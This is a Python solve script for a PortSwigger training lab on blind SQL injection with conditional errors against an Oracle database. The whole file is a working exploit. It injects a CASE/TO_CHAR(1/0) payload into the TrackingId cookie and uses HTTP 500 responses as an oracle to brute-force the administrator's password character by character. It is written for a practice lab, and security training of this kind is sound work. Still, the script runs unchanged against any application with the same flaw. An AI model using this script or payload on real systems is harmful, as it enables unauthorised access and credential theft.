#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Blind SQL injection with conditional errors.
Oracle DB — triggers divide-by-zero on true conditions to extract admin password.
"""

import argparse
import re
import string
import requests
import urllib3

urllib3.disable_warnings()

CHARSET = string.ascii_lowercase + string.digits


def inject(lab_host: str, session_cookie: str, tracking_id: str, char: str, pos: int) -> bool:
    payload = (
        f"{tracking_id}' AND (SELECT CASE WHEN (SUBSTR(password,{pos},1)='{char}') "
        f"THEN TO_CHAR(1/0) ELSE 'a' END FROM users WHERE username='administrator')='a'--"
    )
    resp = requests.get(
        f"https://{lab_host}/",
        headers={"Cookie": f"TrackingId={payload}; session={session_cookie}"},
        verify=False,
    )
    return resp.status_code == 500


def get_cookies(lab_host: str) -> tuple:
    resp = requests.get(f"https://{lab_host}/", verify=False)
    cookies = resp.headers.get("Set-Cookie", "")
    tid = re.search(r'TrackingId=([^;]+)', cookies)
    sid = re.search(r'session=([^;]+)', cookies)
    return (tid.group(1) if tid else "x"), (sid.group(1) if sid else "x")


def extract_password(lab_host: str, tracking_id: str, session: str) -> str:
    password = ""
    for pos in range(1, 21):
        for char in CHARSET:
            if inject(lab_host, session, tracking_id, char, pos):
                password += char
                print(f"\r[*] Password so far: {password}", end="", flush=True)
                break
    print()
    return password


def main():
    parser = argparse.ArgumentParser(description="Blind SQLi conditional errors (Oracle) — extract admin password")
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    parser.add_argument("--tracking-id", help="TrackingId cookie value")
    parser.add_argument("--session", help="Session cookie value")
    args = parser.parse_args()

    if args.tracking_id and args.session:
        tid, sid = args.tracking_id, args.session
    else:
        tid, sid = get_cookies(args.lab_host)

    print(f"[*] TrackingId: {tid}")
    password = extract_password(args.lab_host, tid, sid)
    print(f"[+] Administrator password: {password}")


if __name__ == "__main__":
    main()
